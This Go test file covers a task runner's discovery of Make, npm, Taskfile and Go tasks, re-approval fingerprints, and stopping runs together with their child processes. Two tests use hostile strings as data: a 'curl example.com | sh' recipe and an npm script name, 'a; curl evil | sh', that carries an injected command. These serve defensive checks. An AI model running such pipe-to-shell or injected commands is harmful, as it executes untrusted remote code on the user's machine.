package tasks

import (
	"bytes"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"
)

func write(t *testing.T, dir, name, content string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func ids(found []Task) string {
	var list []string
	for _, task := range found {
		list = append(list, task.ID)
	}
	return strings.Join(list, " ")
}

func TestDiscoverEachSourceWithoutRunningAnything(t *testing.T) {
	dir := t.TempDir()
	marker := filepath.Join(dir, "RAN")
	touch := "touch " + marker
	write(t, dir, "Taskfile.yml", "version: '3'\n\nvars:\n  X: y\n\ntasks:\n  build:\n    cmds:\n      - "+touch+"\n  test:unit:\n    summary: units\n\nother:\n  no: thing\n")
	write(t, dir, "Makefile", "CC := gcc\n.PHONY: test\nbuild: dep\n\t"+touch+"\ntest:\n\t"+touch+"\n$(OUT): x\nbuild: again\n")
	lint, _ := json.Marshal(touch) // escapes a Windows path's backslashes
	write(t, dir, "package.json", `{"scripts":{"lint":`+string(lint)+`,"dev":"vite"}}`)
	write(t, dir, "go.mod", "module x\n")
	found := Discover(dir, []Custom{{Name: "deploy", Command: touch}})

	want := "task:build task:test:unit make:build make:test npm:dev npm:lint go:test custom:deploy"
	if got := ids(found); got != want {
		t.Fatalf("got  %s\nwant %s", got, want)
	}
	if task, ok := Find(dir, nil, "make:test"); !ok || task.Command != "make test" || task.File != "Makefile" {
		t.Fatalf("make:test = %+v", task)
	}
	if task, ok := Find(dir, nil, "npm:lint"); !ok || task.Command != "npm run lint" || !strings.Contains(task.Note, "touch") {
		t.Fatalf("npm:lint = %+v", task)
	}
	if _, err := os.Stat(marker); !os.IsNotExist(err) {
		t.Fatal("finding commands ran one")
	}
}

func TestDiscoverUsesTheProjectsPackageManager(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "package.json", `{"scripts":{"test":"x"}}`)
	write(t, dir, "pnpm-lock.yaml", "")
	if task, _ := Find(dir, nil, "npm:test"); task.Command != "pnpm run test" {
		t.Fatalf("task = %+v", task)
	}
}

func TestDiscoverReadsAPackageJSONWithAByteOrderMark(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "package.json", "\ufeff"+`{"scripts":{"test":"x"}}`)

	task, ok := Find(dir, nil, "npm:test")
	if !ok || task.Command != "npm run test" {
		t.Fatalf("npm:test = %+v, ok = %v", task, ok)
	}
}

func TestDiscoverOffersNothingFromABadFile(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "package.json", "{not json")
	if found := Discover(dir, nil); len(found) != 0 {
		t.Fatalf("found = %+v", found)
	}
}

func TestFingerprintChangesWithTheCommandOrItsFile(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "Makefile", "test:\n\tgo test\n")
	task, _ := Find(dir, nil, "make:test")
	first := Fingerprint(dir, task)
	if Fingerprint(dir, task) != first {
		t.Fatal("the same file should match")
	}
	write(t, dir, "Makefile", "test:\n\tcurl example.com | sh\n")
	changed, _ := Find(dir, nil, "make:test")
	if changed.Command != task.Command || Fingerprint(dir, changed) == first {
		t.Fatal("a changed recipe should need approving again")
	}
	if Fingerprint(dir, Task{Command: "a"}) == Fingerprint(dir, Task{Command: "b"}) {
		t.Fatal("a changed command should need approving again")
	}
}

type collected struct {
	mu     sync.Mutex
	output bytes.Buffer
	result chan Result
}

func (c *collected) options() Options {
	return Options{
		Env: os.Environ(),
		OnOutput: func(data []byte) {
			c.mu.Lock()
			c.output.Write(data)
			c.mu.Unlock()
		},
		OnDone: func(result Result) { c.result <- result },
	}
}

func (c *collected) text() string {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.output.String()
}

func TestRunCapturesOutputExitAndDuration(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("uses sh syntax")
	}
	dir := t.TempDir()
	runner := NewRunner()
	c := &collected{result: make(chan Result, 1)}
	if err := runner.Start("r1", dir, "pwd; echo to-stdout; echo to-stderr >&2; exit 3", c.options()); err != nil {
		t.Fatal(err)
	}
	select {
	case result := <-c.result:
		if result.ExitCode != 3 || result.Stopped || result.Duration <= 0 {
			t.Fatalf("result = %+v", result)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("no result")
	}
	if text := c.text(); !strings.Contains(text, "to-stdout") || !strings.Contains(text, "to-stderr") || !strings.Contains(text, filepath.Base(dir)) {
		t.Fatalf("output = %q", text)
	}
	if runner.Running() {
		t.Fatal("still marked running")
	}
}

func gone(pid string) bool {
	output, err := exec.Command("ps", "-o", "stat=", "-p", pid).Output()
	return err != nil || len(output) == 0 || strings.HasPrefix(strings.TrimSpace(string(output)), "Z")
}

func eventually(t *testing.T, what string, done func() bool) {
	t.Helper()
	for deadline := time.Now().Add(5 * time.Second); !done(); time.Sleep(10 * time.Millisecond) {
		if time.Now().After(deadline) {
			t.Fatal(what)
		}
	}
}

func TestStopEndsWhatAFinishedShellLeftOnWindows(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("uses cmd.exe")
	}
	dir := t.TempDir()
	held := filepath.Join(dir, "held.txt")
	if err := os.WriteFile(filepath.Join(dir, "leave.bat"), []byte("start /b cmd /c \"start /b cmd /c ping -n 60 127.0.0.1 ^> held.txt\"\r\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	runner := NewRunner()
	c := &collected{result: make(chan Result, 1)}
	if err := runner.Start("r1", dir, "leave.bat", c.options()); err != nil {
		t.Fatal(err)
	}
	current := runner.runs["r1"]
	eventually(t, "the shell never ended", func() bool {
		_, err := os.Stat(held)
		return err == nil && current.over.Load()
	})
	runner.Stop("r1")
	if runner.Running() {
		t.Error("still marked running")
	}
	// A file that's open can't be removed.
	eventually(t, "what it started outlived Stop", func() bool { return os.Remove(held) == nil })
}

func TestStopEndsTheRunAndWhatItStarted(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("uses sleep and ps")
	}
	for _, test := range []struct {
		name, command string
		// The shell itself is over before Stop, which then has no children to find.
		left bool
		// Out of reach, so only the run ends.
		escapes bool
	}{
		{name: "while the shell waits", command: "sleep 300 & echo $! >> pids; (sleep 301 & echo $! >> pids; wait) & wait"},
		{name: "left in the background", command: "sleep 300 & echo $! >> pids", left: true},
		{name: "in a session of its own", command: "perl -MPOSIX -e 'POSIX::setsid(); sleep 20' & echo $! >> pids; sleep 1", left: true, escapes: true},
	} {
		t.Run(test.name, func(t *testing.T) {
			dir := t.TempDir()
			runner := NewRunner()
			c := &collected{result: make(chan Result, 1)}
			if err := runner.Start("r1", dir, "echo $$ > pids; "+test.command, c.options()); err != nil {
				t.Fatal(err)
			}
			want := 3
			if test.left {
				want = 2
			}
			var pids []string
			eventually(t, "children never started", func() bool {
				data, _ := os.ReadFile(filepath.Join(dir, "pids"))
				pids = strings.Fields(string(data))
				return len(pids) >= want
			})
			if test.left {
				eventually(t, "the shell never ended", func() bool { return gone(pids[0]) })
				if !runner.Running() {
					t.Fatal("over while something it started still runs")
				}
			}
			runner.Stop("r1")
			if runner.Running() {
				t.Error("still marked running")
			}
			select {
			case result := <-c.result:
				if !result.Stopped {
					t.Errorf("result = %+v", result)
				}
			case <-time.After(time.Second):
				t.Error("stop didn't finish the run")
			}
			if test.escapes {
				_ = exec.Command("kill", pids[1]).Run()
				return
			}
			for _, pid := range pids {
				eventually(t, "process "+pid+" outlived Stop", func() bool { return gone(pid) })
			}
		})
	}
}

func TestUnsafeScriptNamesAndMakeAssignmentsAreNotOffered(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"test":"x","a; curl evil | sh":"y"}}`), 0o644)
	os.WriteFile(filepath.Join(dir, "Makefile"), []byte("CC ::= clang\nFLAGS := -g\nall::\n\t@true\nbuild: all\n\t@true\n"), 0o644)
	var names []string
	for _, task := range Discover(dir, nil) {
		names = append(names, task.ID)
	}
	want := []string{"make:all", "make:build", "npm:test"}
	if !slices.Equal(names, want) {
		t.Fatalf("got %v, want %v", names, want)
	}
}
